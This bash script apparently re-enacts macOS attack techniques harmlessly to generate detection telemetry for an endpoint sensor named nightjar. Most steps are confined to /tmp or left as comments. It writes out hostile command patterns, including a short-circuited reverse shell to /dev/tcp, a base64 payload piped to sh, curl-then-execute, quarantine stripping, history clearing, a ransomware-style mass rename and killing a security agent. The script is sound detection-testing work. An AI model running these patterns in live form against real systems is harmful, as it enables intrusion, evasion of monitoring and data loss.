#!/bin/bash
# Harmless re-enactments of macOS attack techniques. Each step produces the telemetry a real
# attack would, without network access, persistence, prompts or changes outside /tmp/nj-sim.
set -u
W=/tmp/nj-sim
rm -rf "$W"; mkdir -p "$W/docs" "$W/.cache" "$W/Documents"
step() { printf '%-34s %s\n' "$1" "$2"; }

step download-then-execute "curl writes a script to /tmp, then sh runs it"
printf 'echo stage two ran\n' > "$W/.src.sh"
curl -s -o "$W/stage.sh" "file://$W/.src.sh"
( cd "$W" && sh ./stage.sh >/dev/null )

step osascript-password-prompt "dialog text only in a comment, nothing is shown"
osascript -e '-- display dialog "macOS needs your password" default answer "" with hidden answer' >/dev/null

step keychain-secret-dump "asks for a password item that does not exist"
security find-generic-password -s nightjar-sim-no-such-item -w >/dev/null 2>&1

step quarantine-attribute-removed "strips quarantine from a scratch file"
touch "$W/app.bin"; xattr -d com.apple.quarantine "$W/app.bin" 2>/dev/null

step reverse-shell-command-line "short-circuited by true, never connects"
bash -c 'true || bash -i >& /dev/tcp/127.0.0.1/9 0>&1'

step decoded-payload-to-interpreter "decodes 'echo nightjar' and runs it"
sh -c 'echo ZWNobyBuaWdodGphcgo= | base64 -d | sh' >/dev/null

step host-discovery-burst "six survey commands from one shell"
bash -c 'whoami; id; uname -a; sw_vers; ifconfig -l; csrutil status; :' >/dev/null 2>&1

step unsigned-exec-from-temp-or-hidden "compiles and runs an ad hoc signed binary in a hidden folder"
printf 'int main(void){return 0;}\n' > "$W/p.c"
cc -o "$W/.cache/payload" "$W/p.c" 2>/dev/null && "$W/.cache/payload"

step login-item-added-via-applescript "login item text only in a comment"
osascript -e '-- tell application "System Events" to make login item at end with properties {path:"/x"}' >/dev/null

step shell-history-cleared "unsets HISTFILE in a throwaway shell"
bash -c 'unset HISTFILE'

step user-data-archived-to-temp "zips a fake Documents folder into /tmp"
echo notes > "$W/Documents/readme.txt"
zip -q "$W/loot.zip" "$W/Documents/readme.txt"

step mass-file-rename "one process renames 60 scratch files"
python3 - "$W/docs" <<'PY'
import os, sys
d = sys.argv[1]
for i in range(60):
    open(f"{d}/report{i}.docx", "w").close()
for i in range(60):
    os.rename(f"{d}/report{i}.docx", f"{d}/report{i}.docx.locked")
PY

step edr-sensor-tampering "kills a compiled decoy named nightjar-agent"
printf '#include <unistd.h>\nint main(void){sleep(30);return 0;}\n' > "$W/d.c"
mkdir -p "$W/target/debug"
cc -o "$W/target/debug/nightjar-agent" "$W/d.c" && { "$W/target/debug/nightjar-agent" & D=$!; sleep 0.5; kill -TERM $D; wait $D 2>/dev/null; }

rm -rf "$W"
echo done
